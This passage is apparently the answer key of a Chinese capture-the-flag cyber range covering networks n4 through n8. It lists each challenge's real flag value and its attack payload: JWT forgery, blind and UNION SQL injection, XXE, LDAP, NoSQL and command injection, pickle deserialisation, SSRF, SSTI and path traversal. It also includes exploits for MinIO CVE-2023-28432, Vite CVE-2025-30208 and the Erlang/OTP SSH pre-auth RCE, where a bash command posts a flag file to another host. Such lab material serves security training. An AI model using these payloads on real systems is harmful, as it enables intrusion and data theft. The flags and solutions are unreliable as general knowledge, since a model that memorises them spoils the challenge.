- 入口路径：`/api/admin`
- 类型：标准运行时服务
- 实测 Flag：`flag{26f43031-a932-4b2e-89fc-a6e49b2a9398}`

1. 通过本层入口或上一层网关访问 `l4-scheduler` 的 `/docs`，确认业务路径 `/api/admin`。
2. `GET /api/admin` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?<binding_param>=<binding_value>
Authorization: Bearer <header {"alg":"none"} + payload {"role":"admin","sub":"<guide.jwt_sub>"}>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`jwt_none`。

## flag35 · l4-scheduler · sqli_blind（450 分）

- 目标服务：`l4-scheduler`
- 入口路径：`/api/check`
- 类型：标准运行时服务
- 实测 Flag：`flag{0d4582c3-c409-4385-98c3-210e654e4c3c}`

1. 通过本层入口或上一层网关访问 `l4-scheduler` 的 `/docs`，确认业务路径 `/api/check`。
2. `GET /api/check` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
  # 布尔盲注：id 参数与 items.id 比较，返回 {"ok":true/false}
id=0 OR unicode(substr((SELECT value FROM "<guide.table>"),<pos>,1)) > <mid>
  # 对 pos=1..42 做二分查找，恢复完整 flag{...}。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`sqli_blind`。

## flag36 · l4-scheduler · jwt_kid（800 分）

- 目标服务：`l4-scheduler`
- 入口路径：`/api/operator`
- 类型：标准运行时服务
- 实测 Flag：`flag{e14e7c4d-a121-426b-b9ec-ffed36fb3329}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l4-scheduler` 的 `/docs`，确认业务路径 `/api/operator`。
2. `GET /api/operator` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
header={"alg":"HS256","kid":"<guide.kid>"}; payload={"role":"admin"}
  # kid 指向 /dev/null，读取密钥失败后按空字节串计算 HMAC-SHA256
Authorization: Bearer <header_b64>.<payload_b64>.<hmac_sha256(empty, header_b64.payload_b64)>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l4.py` 的 `solve()`，kind=`jwt_kid`。

---

# n5 数据网络

## flag37 · l5-db · hardcoded_secret（200 分）

- 目标服务：`l5-db`
- 入口路径：`/api/console`
- 类型：标准运行时服务
- 实测 Flag：`flag{b66b4908-8fc2-4e73-8543-7269ed7dd7f4}`

1. 通过本层入口或上一层网关访问 `l5-db` 的 `/docs`，确认业务路径 `/api/console`。
2. `GET /api/console` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/app.js
  # 从 JS 中取出 API_TOKEN="..."
GET <instance>/admin?token=<API_TOKEN>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`hardcoded_secret`。

## flag38 · l5-db · mass_assignment（200 分）

- 目标服务：`l5-db`
- 入口路径：`/api/profile`
- 类型：标准运行时服务
- 实测 Flag：`flag{8e920823-8e2f-44aa-b87b-a0ae5d51c270}`

1. 通过本层入口或上一层网关访问 `l5-db` 的 `/docs`，确认业务路径 `/api/profile`。
2. `GET /api/profile` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"role":"<guide.role>"}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`mass_assignment`。

## flag39 · l5-db · xxe（450 分）

- 目标服务：`l5-db`
- 入口路径：`/api/import`
- 类型：标准运行时服务
- 实测 Flag：`flag{380c545e-5191-413a-9d38-469dfa781225}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l5-db` 的 `/docs`，确认业务路径 `/api/import`。
2. `GET /api/import` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/xml
<?xml version="1.0"?>
<!DOCTYPE x [<!ENTITY <guide.entity> SYSTEM "file:///answers/<fid>">]>
<x>&<guide.entity>;</x>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`xxe`。

## flag40 · l5-objectstore · ldap（450 分）

- 目标服务：`l5-objectstore`
- 入口路径：`/directory`
- 类型：标准运行时服务
- 实测 Flag：`flag{76970a29-11c0-4026-bec7-b63994d4bd18}`

1. 通过本层入口或上一层网关访问 `l5-objectstore` 的 `/docs`，确认业务路径 `/directory`。
2. `GET /directory` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?uid=*)(uid=<guide.jwt_sub>*&password=x&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`ldap`。

## flag41 · l5-minio1 · minio_env_leak（450 分）

- 目标服务：`l5-minio1`
- 入口路径：`/minio/bootstrap/v1/verify`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{960d5d4a-d5de-44f7-b2cc-314ea767e397}`

目标 `l5-minio1/2/3:9000`，MinIO 2023-02-27 的 bootstrap 环境变量泄漏（CVE-2023-28432）。

```http
POST /minio/bootstrap/v1/verify HTTP/1.1
Content-Type: application/json

{}
```

响应包含 `MinioEnv`，其中 `MINIO_ROOT_PASSWORD` 由容器入口脚本设置为 `/answers/flag41`。

对应脚本：`writeup/l5.py` 的 `solve_minio()`。

## flag42 · l5-objectstore · crlf（450 分）

- 目标服务：`l5-objectstore`
- 入口路径：`/api/mail`
- 类型：标准运行时服务
- 实测 Flag：`flag{84f69fe0-44ec-433a-8c16-684be58d6ed9}`

1. 通过本层入口或上一层网关访问 `l5-objectstore` 的 `/docs`，确认业务路径 `/api/mail`。
2. `GET /api/mail` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?to=x%0d%0a<guide.header>: audit&<binding_param>=<binding_value>
GET <instance>/outbox
  # 注入的头包含 flag，从 outbox 消息中提取。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`crlf`。

## flag43 · l5-kms · pickle（450 分）

- 目标服务：`l5-kms`
- 入口路径：`/api/object`
- 类型：标准运行时服务
- 实测 Flag：`flag{36e8574c-28e1-4834-890a-301c98508bcb}`

1. 通过本层入口或上一层网关访问 `l5-kms` 的 `/docs`，确认业务路径 `/api/object`。
2. `GET /api/object` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"blob":"<python pickle 的 base64>"}
  # 对象 __reduce__ 调用 subprocess.check_output(["sh","-c","cat /answers/<fid> # <guide.marker>"])
  # 原始 pickle 字节中必须包含 marker 字符串。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`pickle`。

## flag44 · l5-kms-ops · race（800 分）

- 目标服务：`l5-kms-ops`
- 入口路径：`/api/coupon`
- 类型：标准运行时服务
- 实测 Flag：`flag{f7fcfe41-db1f-4a83-a7ac-8e939b46b7a8}`

1. 通过本层入口或上一层网关访问 `l5-kms-ops` 的 `/docs`，确认业务路径 `/api/coupon`。
2. `GET /api/coupon` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
  # 并发发起 4 个请求；处理器 sleep 0.08 秒后再消费优惠券
GET <instance>?code=<guide.race_code>  (并发 4 次)
  # 第二个请求拿到 granted>=2 与 flag。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`race`。

## flag45 · l5-kms-ops · zip_symlink（800 分）

- 目标服务：`l5-kms-ops`
- 入口路径：`/archive`
- 类型：标准运行时服务
- 实测 Flag：`flag{898e1677-7fee-43bd-95b8-04da83b9766a}`

1. 通过本层入口或上一层网关访问 `l5-kms-ops` 的 `/docs`，确认业务路径 `/archive`。
2. `GET /archive` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"zip_b64":"<包含符号链接 <guide.zip_name> -> /answers/<fid> 的 zip>"}
GET <instance>/files?name=<guide.zip_name>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l5.py` 的 `solve()`，kind=`zip_symlink`。

---

# n6 研发网络

## flag46 · l6-git · trust_header（450 分）

- 目标服务：`l6-git`
- 入口路径：`/internal/status`
- 类型：标准运行时服务
- 实测 Flag：`flag{6d7e1535-2215-41d8-8cd7-7ac11e675f17}`

1. 通过本层入口或上一层网关访问 `l6-git` 的 `/docs`，确认业务路径 `/internal/status`。
2. `GET /internal/status` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>       Header: <guide.header>: <guide.header_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`trust_header`。

## flag47 · l6-git · log_injection（450 分）

- 目标服务：`l6-git`
- 入口路径：`/audit`
- 类型：标准运行时服务
- 实测 Flag：`flag{7c18b153-f23e-46bb-89d7-424995bd0a35}`

1. 通过本层入口或上一层网关访问 `l6-git` 的 `/docs`，确认业务路径 `/audit`。
2. `GET /audit` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>/log     Content-Type: application/json
{"msg":"<guide.marker>"}
GET <instance>/verify
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`log_injection`。

## flag48 · l6-git · state_write（450 分）

- 目标服务：`l6-git`
- 入口路径：`/control`
- 类型：标准运行时服务
- 实测 Flag：`flag{931a4d5e-a097-4d30-811e-599825b13146}`

1. 通过本层入口或上一层网关访问 `l6-git` 的 `/docs`，确认业务路径 `/control`。
2. `GET /control` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/write?coil=<guide.coil>&value=<guide.coil_value>
GET <instance>/read
  # registers["40001"] 即 flag。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`state_write`。

## flag49 · l6-ci · exposed_backup（450 分）

- 目标服务：`l6-ci`
- 入口路径：`/backup`
- 类型：标准运行时服务
- 实测 Flag：`flag{0c9a3611-8e36-411a-a7bf-f83cb1289ca2}`

1. 通过本层入口或上一层网关访问 `l6-ci` 的 `/docs`，确认业务路径 `/backup`。
2. `GET /backup` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/download?name=<guide.backup>
  # 返回 archive_b64；base64 解码后解 tar.gz，读 manifest.txt 中的 flag=...
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`exposed_backup`。

## flag50 · l6-ci · nosql（450 分）

- 目标服务：`l6-ci`
- 入口路径：`/auth`
- 类型：标准运行时服务
- 实测 Flag：`flag{8a4662c1-36de-4a01-8822-cfc67c9b9b24}`

1. 通过本层入口或上一层网关访问 `l6-ci` 的 `/docs`，确认业务路径 `/auth`。
2. `GET /auth` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"<guide.u_field>":{"$ne":null},"<guide.p_field>":{"$ne":null}}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`nosql`。

## flag51 · l6-vite · vite_fs_read（800 分）

- 目标服务：`l6-vite`
- 入口路径：`/@fs//answers/flag51?raw??`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{8f96fa4b-4cfc-44a0-9543-346732adde32}`

目标 `l6-vite:5173`，Vite 6.2.2 的 `/@fs` 文件读取（CVE-2025-30208）。

```http
GET /@fs//answers/flag51?raw?? HTTP/1.1
```

双问号绕过文件系统访问限制，响应 `export default "flag{...}"`。

对应脚本：`writeup/l6.py` 的 `solve_vite()`。

## flag52 · l6-registry · cert_misissue（800 分）

- 目标服务：`l6-registry`
- 入口路径：`/pki`
- 类型：标准运行时服务
- 实测 Flag：`flag{053fc31f-908d-40db-b3df-61cc4d1bc773}`

1. 通过本层入口或上一层网关访问 `l6-registry` 的 `/docs`，确认业务路径 `/pki`。
2. `GET /pki` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>/sign   Content-Type: application/json
{"cn":"<guide.cn>"}  -> sig
GET <instance>/admin?cn=<guide.cn>&sig=<sig>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`cert_misissue`。

## flag53 · l6-registry · kms_alias（800 分）

- 目标服务：`l6-registry`
- 入口路径：`/kms`
- 类型：标准运行时服务
- 实测 Flag：`flag{acbd3d8b-8a40-43ca-b083-bb2ebae05067}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l6-registry` 的 `/docs`，确认业务路径 `/kms`。
2. `GET /kms` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?alias=<guide.alias>&<binding_param>=<binding_value>
  # guide.alias 形如 alias/../<label>，normpath 后命中 <guide.alias_target>。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`kms_alias`。

## flag54 · l6-registry · db_link（800 分）

- 目标服务：`l6-registry`
- 入口路径：`/linked`
- 类型：标准运行时服务
- 实测 Flag：`flag{0e01c275-6563-409a-b57d-33ce941afddd}`

1. 通过本层入口或上一层网关访问 `l6-registry` 的 `/docs`，确认业务路径 `/linked`。
2. `GET /linked` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?q=' UNION SELECT value FROM remote."<guide.remote_table>"-- &<binding_param>=<binding_value>
Header: <guide.header>: <guide.header_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l6.py` 的 `solve()`，kind=`db_link`。

---

# n7 生产网络

## flag55 · l7-hmi-audit · sqli_union（450 分）

- 目标服务：`l7-hmi-audit`
- 入口路径：`/api/search`
- 类型：标准运行时服务
- 实测 Flag：`flag{f267b09f-d4e1-4fb8-98d9-b96a0a12dd5c}`

1. 通过本层入口或上一层网关访问 `l7-hmi-audit` 的 `/docs`，确认业务路径 `/api/search`。
2. `GET /api/search` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?q=' UNION SELECT value FROM "<guide.table>"-- &<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`sqli_union`。

## flag56 · l7-hmi-audit · path_traversal（450 分）

- 目标服务：`l7-hmi-audit`
- 入口路径：`/api/export`
- 类型：标准运行时服务
- 实测 Flag：`flag{52e592c7-f100-4d1a-b61e-2a021d0a10be}`

1. 通过本层入口或上一层网关访问 `l7-hmi-audit` 的 `/docs`，确认业务路径 `/api/export`。
2. `GET /api/export` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?file=../../answers/<fid>&tag=<guide.path_tag>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`path_traversal`。

## flag57 · l7-hmi · cmdi（450 分）

- 目标服务：`l7-hmi`
- 入口路径：`/api/diag`
- 类型：标准运行时服务
- 实测 Flag：`flag{d2ab0540-e8cb-4307-a7e1-8b9ec2978f19}`

1. 通过本层入口或上一层网关访问 `l7-hmi` 的 `/docs`，确认业务路径 `/api/diag`。
2. `GET /api/diag` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?host=<guide.diag_probe>;cat /answers/<fid>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`cmdi`。

## flag58 · l7-plc · ssrf（450 分）

- 目标服务：`l7-plc`
- 入口路径：`/api/fetch`
- 类型：标准运行时服务
- 实测 Flag：`flag{3c9afcc0-384e-41d1-8745-b91154eb5a0d}`

1. 通过本层入口或上一层网关访问 `l7-plc` 的 `/docs`，确认业务路径 `/api/fetch`。
2. `GET /api/fetch` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?url=http://127.0.0.1:8000/internal/flag/<fid>&probe=<guide.probe>&<binding_param>=<binding_value>
  # SSRF 处理器会为该内网请求补上 X-Internal-Key / X-Internal-Flag 头部。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`ssrf`。

## flag59 · l7-plc · ssti（800 分）

- 目标服务：`l7-plc`
- 入口路径：`/api/render`
- 类型：标准运行时服务
- 实测 Flag：`flag{eda2d9dc-8916-4109-a182-af117059e251}`

1. 通过本层入口或上一层网关访问 `l7-plc` 的 `/docs`，确认业务路径 `/api/render`。
2. `GET /api/render` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?name={{config['flag']}}&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`ssti`。

## flag60 · l7-plc · idor（800 分）

- 目标服务：`l7-plc`
- 入口路径：`/api/documents`
- 类型：标准运行时服务
- 实测 Flag：`flag{a878c425-9466-4281-90ca-7b354410d448}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l7-plc` 的 `/docs`，确认业务路径 `/api/documents`。
2. `GET /api/documents` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?id=<guide.doc_id>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`idor`。

## flag61 · l7-erlang · erlang_ssh_preauth_rce（800 分）

- 目标服务：`l7-erlang`
- 入口路径：`ssh :2222`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{93478118-bd8e-4a81-8312-acedf8c34d61}`

目标 `l7-erlang:2222`，Erlang/OTP SSH 预认证 RCE（CVE-2025-32433）。

1. 用多层 `CONNECT` 链进入 n7：依次用 L2–L7 的 jump token 连接 l2-wiki、l3-mq、l4-scheduler、l5-kms、l6-registry、l7-erlang:2222。
2. 发送 `SSH-2.0-OpenSSH_9.0`，再发送 `SSH_MSG_KEXINIT`（20）、`SSH_MSG_CHANNEL_OPEN`（90，session）、`SSH_MSG_CHANNEL_REQUEST`（98，exec）。
3. exec 命令为 Erlang 表达式 `os:cmd("bash -c '...'").`，把 `/answers/flag61` 以 HTTP POST 发到 `l7-hmi:8000/collect?nonce=<nonce>`。
4. 通过 L6 网关访问 `l7-hmi` 的 `/collect?nonce=<nonce>` 取回 Flag。

对应脚本：`writeup/l7.py` 的 `solve_erlang()`。

## flag62 · l7-scada · sqli_blind（800 分）

- 目标服务：`l7-scada`
- 入口路径：`/api/check`
- 类型：标准运行时服务
- 实测 Flag：`flag{d4876c06-99c3-4665-b43f-56224efb58af}`

1. 通过本层入口或上一层网关访问 `l7-scada` 的 `/docs`，确认业务路径 `/api/check`。
2. `GET /api/check` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
  # 布尔盲注：id 参数与 items.id 比较，返回 {"ok":true/false}
id=0 OR unicode(substr((SELECT value FROM "<guide.table>"),<pos>,1)) > <mid>
  # 对 pos=1..42 做二分查找，恢复完整 flag{...}。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`sqli_blind`。

## flag63 · l7-scada · jwt_kid（800 分）

- 目标服务：`l7-scada`
- 入口路径：`/api/operator`
- 类型：标准运行时服务
- 实测 Flag：`flag{f6408605-c973-4f54-bf68-10b782c9a5c1}`

1. 通过本层入口或上一层网关访问 `l7-scada` 的 `/docs`，确认业务路径 `/api/operator`。
2. `GET /api/operator` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
header={"alg":"HS256","kid":"<guide.kid>"}; payload={"role":"admin"}
  # kid 指向 /dev/null，读取密钥失败后按空字节串计算 HMAC-SHA256
Authorization: Bearer <header_b64>.<payload_b64>.<hmac_sha256(empty, header_b64.payload_b64)>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l7.py` 的 `solve()`，kind=`jwt_kid`。

---

# n8 安全网络

## flag64 · l8-siem · hardcoded_secret（450 分）

- 目标服务：`l8-siem`
- 入口路径：`/api/console`
- 类型：标准运行时服务
- 实测 Flag：`flag{4db3d3ed-0fda-44b2-9a62-763488247d89}`

1. 通过本层入口或上一层网关访问 `l8-siem` 的 `/docs`，确认业务路径 `/api/console`。
2. `GET /api/console` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/app.js
  # 从 JS 中取出 API_TOKEN="..."
GET <instance>/admin?token=<API_TOKEN>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`hardcoded_secret`。

## flag65 · l8-siem · mass_assignment（450 分）

- 目标服务：`l8-siem`
- 入口路径：`/api/profile`
- 类型：标准运行时服务
- 实测 Flag：`flag{a303288b-c4f3-48ba-8aea-fa591d4311d1}`

1. 通过本层入口或上一层网关访问 `l8-siem` 的 `/docs`，确认业务路径 `/api/profile`。
2. `GET /api/profile` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"role":"<guide.role>"}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`mass_assignment`。

## flag66 · l8-siem · xxe（450 分）

- 目标服务：`l8-siem`
- 入口路径：`/api/import`
- 类型：标准运行时服务
- 实测 Flag：`flag{9d96ecaf-1188-4f9b-8390-5b26dc860148}`
- 特殊：本 Flag 是下一层令牌签发点；先解出同服务其他非盲注 Flag，再重放本请求，响应中会出现 `jump_token`。

1. 通过本层入口或上一层网关访问 `l8-siem` 的 `/docs`，确认业务路径 `/api/import`。
2. `GET /api/import` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/xml
<?xml version="1.0"?>
<!DOCTYPE x [<!ENTITY <guide.entity> SYSTEM "file:///answers/<fid>">]>
<x>&<guide.entity>;</x>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`xxe`。

## flag67 · l8-backup · ldap（800 分）

- 目标服务：`l8-backup`
- 入口路径：`/directory`
- 类型：标准运行时服务
- 实测 Flag：`flag{5f97d28e-a58a-4f3f-bd4c-7ec364e07021}`

1. 通过本层入口或上一层网关访问 `l8-backup` 的 `/docs`，确认业务路径 `/directory`。
2. `GET /directory` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?uid=*)(uid=<guide.jwt_sub>*&password=x&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`ldap`。

## flag68 · l8-backup · graphql（800 分）

- 目标服务：`l8-backup`
- 入口路径：`/graphql`
- 类型：标准运行时服务
- 实测 Flag：`flag{c7b77453-898c-42f1-8db0-ab51e89d8c82}`

1. 通过本层入口或上一层网关访问 `l8-backup` 的 `/docs`，确认业务路径 `/graphql`。
2. `GET /graphql` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
